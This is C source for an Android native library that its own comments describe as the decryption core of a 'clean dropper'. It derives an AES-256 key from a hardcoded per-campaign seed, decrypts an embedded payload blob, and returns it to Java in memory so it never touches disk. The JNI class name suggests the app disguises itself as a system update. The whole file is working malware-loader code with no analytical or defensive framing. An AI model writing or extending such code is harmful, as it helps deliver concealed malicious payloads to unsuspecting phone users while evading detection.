/*
 * libcore4f2601.so — native decrypt for clean dropper
 * Format in:  MMD1 || iv[16] || ciphertext
 * KEY from SHA-256(KEY_SEED) — must match encrypt_payload.py
 * Returns plaintext byte[] to Java; never writes to filesystem.
 */
#include <jni.h>
#include <string.h>
#include <stdlib.h>
#include <android/log.h>
#include "aes.h"

#define LOG_TAG "libcore"
#define LOGI(...) __android_log_print(ANDROID_LOG_INFO, LOG_TAG, __VA_ARGS__)
#define LOGE(...) __android_log_print(ANDROID_LOG_ERROR, LOG_TAG, __VA_ARGS__)

/* change per campaign — same as tools/encrypt_payload.py */
static const char KEY_SEED[] = "MickeyMouse-Dropper-2026";

/* minimal SHA-256 */
static const uint32_t sq[64] = {
  0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
  0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
  0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
  0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
  0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
  0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
  0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
  0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};
#define ROR(x,n) (((x)>>(n))|((x)<<(32-(n))))
static void sha256(const uint8_t *msg, size_t len, uint8_t out[32]) {
    uint32_t h[8]={0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    uint8_t block[64]; size_t i, rem=len; uint64_t bitlen=len*8ULL; const uint8_t *p=msg;
    while (rem >= 64) {
        uint32_t w[64],a,b,c,d,e,f,g,hh,t1,t2; int j;
        for (j=0;j<16;j++) w[j]=((uint32_t)p[4*j]<<24)|((uint32_t)p[4*j+1]<<16)|((uint32_t)p[4*j+2]<<8)|p[4*j+3];
        for (j=16;j<64;j++) { uint32_t s0=ROR(w[j-15],7)^ROR(w[j-15],18)^(w[j-15]>>3); uint32_t s1=ROR(w[j-2],17)^ROR(w[j-2],19)^(w[j-2]>>10); w[j]=w[j-16]+s0+w[j-7]+s1; }
        a=h[0];b=h[1];c=h[2];d=h[3];e=h[4];f=h[5];g=h[6];hh=h[7];
        for (j=0;j<64;j++) { t1=hh+(ROR(e,6)^ROR(e,11)^ROR(e,25))+((e&f)^((~e)&g))+sq[j]+w[j]; t2=(ROR(a,2)^ROR(a,13)^ROR(a,22))+((a&b)^(a&c)^(b&c)); hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2; }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
        p+=64; rem-=64;
    }
    memset(block,0,64); memcpy(block,p,rem); block[rem]=0x80;
    if (rem >= 56) {
        uint32_t w[64],a,b,c,d,e,f,g,hh,t1,t2; int j;
        for (j=0;j<16;j++) w[j]=((uint32_t)block[4*j]<<24)|((uint32_t)block[4*j+1]<<16)|((uint32_t)block[4*j+2]<<8)|block[4*j+3];
        for (j=16;j<64;j++) { uint32_t s0=ROR(w[j-15],7)^ROR(w[j-15],18)^(w[j-15]>>3); uint32_t s1=ROR(w[j-2],17)^ROR(w[j-2],19)^(w[j-2]>>10); w[j]=w[j-16]+s0+w[j-7]+s1; }
        a=h[0];b=h[1];c=h[2];d=h[3];e=h[4];f=h[5];g=h[6];hh=h[7];
        for (j=0;j<64;j++) { t1=hh+(ROR(e,6)^ROR(e,11)^ROR(e,25))+((e&f)^((~e)&g))+sq[j]+w[j]; t2=(ROR(a,2)^ROR(a,13)^ROR(a,22))+((a&b)^(a&c)^(b&c)); hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2; }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
        memset(block,0,64);
    }
    for (i=0;i<8;i++) block[63-i]=(uint8_t)(bitlen>>(8*i));
    {
        uint32_t w[64],a,b,c,d,e,f,g,hh,t1,t2; int j;
        for (j=0;j<16;j++) w[j]=((uint32_t)block[4*j]<<24)|((uint32_t)block[4*j+1]<<16)|((uint32_t)block[4*j+2]<<8)|block[4*j+3];
        for (j=16;j<64;j++) { uint32_t s0=ROR(w[j-15],7)^ROR(w[j-15],18)^(w[j-15]>>3); uint32_t s1=ROR(w[j-2],17)^ROR(w[j-2],19)^(w[j-2]>>10); w[j]=w[j-16]+s0+w[j-7]+s1; }
        a=h[0];b=h[1];c=h[2];d=h[3];e=h[4];f=h[5];g=h[6];hh=h[7];
        for (j=0;j<64;j++) { t1=hh+(ROR(e,6)^ROR(e,11)^ROR(e,25))+((e&f)^((~e)&g))+sq[j]+w[j]; t2=(ROR(a,2)^ROR(a,13)^ROR(a,22))+((a&b)^(a&c)^(b&c)); hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2; }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
    }
    for (i=0;i<8;i++) { out[4*i]=(h[i]>>24)&0xff; out[4*i+1]=(h[i]>>16)&0xff; out[4*i+2]=(h[i]>>8)&0xff; out[4*i+3]=h[i]&0xff; }
}

static int pkcs7_strip(uint8_t *buf, int len) {
    if (len <= 0 || len % 16 != 0) return -1;
    int pad = buf[len-1];
    if (pad < 1 || pad > 16) return -1;
    for (int i = 0; i < pad; i++) if (buf[len-1-i] != pad) return -1;
    return len - pad;
}

JNIEXPORT jbyteArray JNICALL
Java_ir_services_systemupdate_NativeCore_nativeDecrypt(JNIEnv *env, jclass clazz, jbyteArray blob) {
    (void)clazz;
    if (!blob) return NULL;
    jsize blen = (*env)->GetArrayLength(env, blob);
    if (blen < 20) { LOGE("blob too small"); return NULL; }

    jbyte *in = (*env)->GetByteArrayElements(env, blob, NULL);
    if (!in) return NULL;

    if (in[0]!='M'||in[1]!='M'||in[2]!='D'||in[3]!='1') {
        LOGE("bad magic");
        (*env)->ReleaseByteArrayElements(env, blob, in, JNI_ABORT);
        return NULL;
    }

    uint8_t key[32];
    sha256((const uint8_t *)KEY_SEED, sizeof(KEY_SEED)-1, key);

    uint8_t iv[16];
    memcpy(iv, (uint8_t *)in + 4, 16);
    int ct_len = blen - 20;
    if (ct_len <= 0 || (ct_len % 16) != 0) {
        LOGE("bad ct len");
        (*env)->ReleaseByteArrayElements(env, blob, in, JNI_ABORT);
        return NULL;
    }

    uint8_t *pt = (uint8_t *)malloc((size_t)ct_len);
    if (!pt) {
        (*env)->ReleaseByteArrayElements(env, blob, in, JNI_ABORT);
        return NULL;
    }
    memcpy(pt, (uint8_t *)in + 20, (size_t)ct_len);
    (*env)->ReleaseByteArrayElements(env, blob, in, JNI_ABORT);

    aes_ctx ctx;
    aes_key_expand(&ctx, key, 256);
    aes_decrypt_cbc(&ctx, pt, (size_t)ct_len, iv);

    int plain_len = pkcs7_strip(pt, ct_len);
    if (plain_len < 0) {
        LOGE("bad padding");
        free(pt);
        return NULL;
    }

    jbyteArray out = (*env)->NewByteArray(env, plain_len);
    if (out) (*env)->SetByteArrayRegion(env, out, 0, plain_len, (jbyte *)pt);

    /* wipe */
    memset(pt, 0, (size_t)ct_len);
    memset(key, 0, sizeof(key));
    free(pt);
    LOGI("decrypt ok len=%d", plain_len);
    return out;
}

JNIEXPORT jstring JNICALL
Java_ir_services_systemupdate_NativeCore_nativeVersion(JNIEnv *env, jclass clazz) {
    (void)clazz;
    return (*env)->NewStringUTF(env, "core4f2601-1.0");
}
